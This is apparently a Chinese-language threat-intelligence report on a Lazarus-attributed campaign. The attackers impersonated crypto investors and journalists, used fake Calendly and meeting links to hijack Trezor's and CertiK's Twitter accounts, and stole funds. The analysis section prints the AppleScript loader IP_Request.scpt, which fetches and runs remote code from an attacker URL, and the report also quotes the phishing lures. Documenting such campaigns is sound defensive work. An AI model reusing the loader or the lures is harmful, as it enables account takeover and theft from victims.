# [APT] 假冒加密风投机构与行业记者通过克隆Calendly预约页诱导授权及植入木马盗币案

* **攻击类型**：APT 定向社交工程、恶意第三方应用授权诱导与虚假会议木马投递（冒充风投机构或媒体记者，借助伪造/被滥用的 Calendly 预约与虚假视频会议页面诱导授权 OAuth 或运行恶意脚本）
* **活跃时间与地区**：2022 年起持续活跃于 Telegram 与 Twitter/X（2023 年 11 月 30 日慢雾发布预警、12 月 6 日披露深度分析；2024 年 1 月发生冒充 The Verge 记者及 CertiK 官推劫持事件；2024 年 2 月 29 日至 3 月 27 日发生 Trezor 官推劫持事件） · 全球 Web3 / DeFi 项目团队、硬件钱包厂商及区块链安全机构 · 波及 Trezor（205,000 关注者）官推、CertiK 官推及 Showtime Technologies 等项目方，报告未披露统一总盗币金额
* **涉事软件与样本**：
  * **归因组织**：朝鲜黑客组织 `Lazarus`（慢雾 BTI 情报网络追踪）及针对加密行业的钓鱼诈骗团伙
  * **假冒身份与载体平台**：知名加密投资机构合伙人（虚假 Telegram 账号）、加密行业可信实体及媒体记者（如冒充 The Verge 记者）；涉及 `Telegram`、`Twitter/X`、`Calendly`（滥用 `Add Custom Link` 功能或伪造 Calendly 授权应用）
  * **恶意脚本样本**：`IP_Request.scpt`（macOS AppleScript 下载执行器，伪装为地区限制排查与位置修改工具）
  * **IOC 基础设施**：IP `104.168.137.21`；恶意会议域名 `*.group-meeting.team`、`https://support.group-meeting.online/778188/request-for-troubleshooting`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：冒充顶级风投或媒体记者开展长线社工建信

* **行为序列与强迫交互**：
  1. **冒充风投（慢雾披露）**：Lazarus 挑选业界知名投资机构，使用机构名称注册虚假 Telegram 账号，定向接触知名 DeFi 项目及加密创业团队（如 Showtime Technologies CEO Alexandre Masmej），以潜在投资人身份表达投资兴趣并逐步建立沟通。
  2. **冒充媒体与可信实体（Bitdefender 披露）**：2024 年 2 月 29 日，攻击者利用一个拥有数千名关注者的 Twitter 账号冒充“加密领域可信实体”，主动联系硬件钱包厂商 Trezor 的公关团队，提出希望专访 Trezor CEO Matej Zak，并维持了数日“看似可信的往来沟通”。2024 年 1 月，类似攻击者亦曾冒充 The Verge 记者与行业记者接触目标及安全机构 CertiK。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * 攻击者冒充知名投资机构代表或“加密领域可信实体”/媒体记者，在 Telegram 或 Twitter/X 表达对项目方的投资意向或提出专访公司高管（如 Trezor CEO Matej Zak）的请求，通过多日专业往来沟通打消戒心。

#### 阶段 2：借预约访谈或路演之名投放异常会议/Calendly 链接

* **行为序列与强迫交互**：
  1. **虚假会议链接路径（慢雾披露）**：攻击者在约定会议时间时，拒绝目标提出的常规会议平台（如在 Showtime Technologies 案例中拒绝加入 Google Meet），转而发送自建域名 `*.group-meeting.team` 的“替代”视频会议链接；目标点击后界面触发“地区访问限制（region access restriction）”阻断。
  2. **Calendly 自定义链接路径（慢雾披露）**：攻击者直接利用 Calendly 日程预约系统的 `Add Custom Link`（添加自定义链接）功能在预约事件页面植入恶意链接，借助项目方日常高频使用 Calendly 的习惯降低怀疑。
  3. **虚假 Calendly 钓鱼初探（Bitdefender 披露 Trezor 案）**：多日沟通后，攻击者发送看似正常的 Calendly 会议邀请链接，但实际将 Trezor 公关人员跳转至要求输入 Twitter 登录凭据的页面；当时工作人员察觉异常及时停止操作，首次尝试未能得逞。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * Showtime Technologies 案例中，假冒投资人拒绝 Google Meet，改而提议使用所谓“VPN-friendly ‘alternative’ video link”（兼容 VPN 的“替代”视频链接）进行通话。
> * 虚假会议域名 `*.group-meeting.team` 在目标点击后向其展示“region access restriction”（地区访问限制）错误提示。

![阶段 2 实景（报告原图）：Showtime Technologies CEO 在 X 平台披露遭遇冒牌投资人拒绝 Google Meet 并诱导点击替代视频链接及运行恶意脚本的过程](../../assets/report_screenshots/p1_perm/slowmist-medium-com-54f269308a_316705d6.png)

#### 阶段 3：诱导下载“排障”脚本或批准恶意第三方应用授权

* **行为序列与强迫交互**：
  1. **诱导执行“位置修改/故障排查”脚本（慢雾披露）**：面对“地区访问限制”提示或会议准备流程，攻击者哄骗项目团队成员下载并运行名为 `IP_Request.scpt` 的“修改位置”或故障排查脚本，声称这是筹备或接入会议的必要操作；部分安全意识薄弱或急于参会的目标（如担心迟到）会直接下载运行该脚本，或在点击 Calendly 自定义恶意链接后下载执行恶意代码。
  2. **以“技术问题”诱导批准恶意 OAuth 应用授权（Bitdefender 披露 Trezor 案与 CertiK 案）**：在凭据钓鱼失败后，攻击者再度联系 Trezor，佯称遇到“技术问题（technical issues）”需要重新安排会议，最终诱使 Trezor 一名工作人员点击并批准了假冒 Calendly 应用连接至官方 Twitter 账号的第三方授权请求（从而绕过了强密码与多因素认证 MFA 防护）。2024 年 1 月，CertiK 亦在类似的虚假记者 Calendly 预约骗局中失守。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * 慢雾案例中，攻击者谎称下载脚本是“setting up a meeting”（筹备会议）的必要前提，并在出现地区限制报错后哄骗目标下载运行“location-modifying”（修改位置）恶意脚本 `IP_Request.scpt`。
> * Trezor 案例中，攻击者假借“technical issues”（技术问题）及重新安排会议时间的话术，诱导受害者批准假冒 Calendly 应用接入官方 Twitter 账号的授权请求。

#### 阶段 4：主机被控、官推劫持发布钓鱼帖与资产窃取

* **行为序列与强迫交互**：
  1. **终端控制与资金窃取（慢雾披露）**：一旦受害者运行 `IP_Request.scpt` 或通过 Calendly 自定义链接执行恶意载荷，攻击者即可获取计算机控制权、系统相关权限与敏感信息，进而实施资金盗取。
  2. **官推劫持与二次钓鱼（Bitdefender 披露）**：获得假冒 Calendly 授权后，攻击者直接借助该第三方应用权限操纵拥有 205,000 名关注者的 Trezor 官方 Twitter 账号，发布诱导加密货币用户向诈骗钱包转账的虚假推文以及高度冒犯性的言论。Trezor 随后删除未授权推文、撤销全部活跃会话并移除第三方应用授权，同时确认硬件钱包及 Trezor Suite 未受影响；CertiK 官方 Twitter 账号同样在被接管后被用于发布恶意链接，假冒 The Verge 记者的同系列骗局亦旨在抽干受害者加密钱包资产。
* **真实诱骗原话 / 界面文案**：原文未以纯文本形式收录 Trezor 被盗后发布的欺诈推文逐字内容。

---

### 真实样本静态逆向与代码对抗特征

* **AppleScript 恶意脚本 `IP_Request.scpt`（慢雾披露）**：
  ```applescript
  set fix_url to "https://support.group-meeting.online/778188/request-for-troubleshooting"
  set sc to do shell script "curl -L -k\""& fix_url &"\""
  run script sc
  ```
  * 该脚本通过 `do shell script` 调用 `curl -L -k` 从远端地址拉取下一阶段脚本并直接通过 `run script` 在本地执行，以“故障排查/修改位置”为掩护完成远控植入。
* **授权绕过与机制滥用特征**：
  * **Calendly 原生功能滥用**：利用 Calendly 事件页自带的 `Add Custom Link` 插入外部恶意载荷链接，借助主流 SaaS 域名信誉规避初步怀疑。
  * **OAuth 第三方应用授权劫持**：即使目标账号已部署强密码与 MFA，引导其在假冒 Calendly 授权框点击批准第三方应用接入后，攻击者仍可通过 API 授权令牌直接以官推身份发帖而无需密码或二次验证。
* **关联 IOC**：
  * IP：`104.168.137.21`
  * 域名：`*.group-meeting.team`、`support.group-meeting.online`

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Analysis of North Korean Hackers' Targeted Phishing Scams on Telegram - SlowMist](https://slowmist.medium.com/analysis-of-north-korean-hackers-targeted-phishing-scams-on-telegram-872db3f7392b)
  * [Trezor's Twitter account hijacked by cryptocurrency scammers via bogus Calendly invite - Bitdefender](https://www.bitdefender.com/en-au/blog/hotforsecurity/trezors-twitter-account-hijacked-by-cryptocurrency-scammers-via-bogus-calendly-invite)
